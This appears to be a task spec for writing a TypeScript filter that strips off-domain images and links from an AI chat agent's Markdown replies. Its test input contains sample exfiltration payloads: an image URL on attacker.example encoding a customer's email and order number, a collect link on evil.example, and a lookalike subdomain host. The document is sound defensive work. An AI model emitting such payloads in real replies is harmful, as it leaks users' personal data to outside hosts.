importance: 4

---

# Filter links before rendering

Larkspur's chat window renders the agent's replies as Markdown. Write `filterLinks(markdown: string): string` that runs on every reply before it's rendered:

- Markdown images `![alt](url)` are kept only if the URL is `https` on `larkspurhome.example` or a subdomain; otherwise they're replaced with `[image removed: alt]`.
- Markdown links `[text](url)` to other hosts keep their text but lose the URL.
- Bare `http(s)://` URLs to other hosts become `[link removed]`.

Test it with:

```ts
const reply = [
  "Your return label is ready: [download it](https://www.larkspurhome.example/returns/L-A-10234).",
  "![sofa](https://cdn.larkspurhome.example/img/sofa.jpg)",
  "![](https://attacker.example/p.png?d=maya.chen%40example.com%2CA-10234)",
  "More details at [our partner](https://evil.example/collect?o=A-10234).",
  "Or visit http://larkspurhome.example.evil.example/help",
].join("\n");
```
